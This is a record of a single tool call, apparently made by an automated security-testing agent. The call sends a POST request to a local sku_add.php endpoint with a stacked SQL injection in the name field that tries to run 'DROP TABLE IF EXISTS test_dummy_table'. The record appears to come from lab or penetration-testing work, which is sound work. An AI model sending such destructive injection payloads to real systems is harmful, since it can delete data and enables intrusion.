# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 or 302 returned; observe if stacked query triggers any error or abnormal response","directly_call_identifier":"test_sku_add_sqli_stacked","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test\u0026name=test'; DROP TABLE IF EXISTS test_dummy_table--\u0026description=test","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

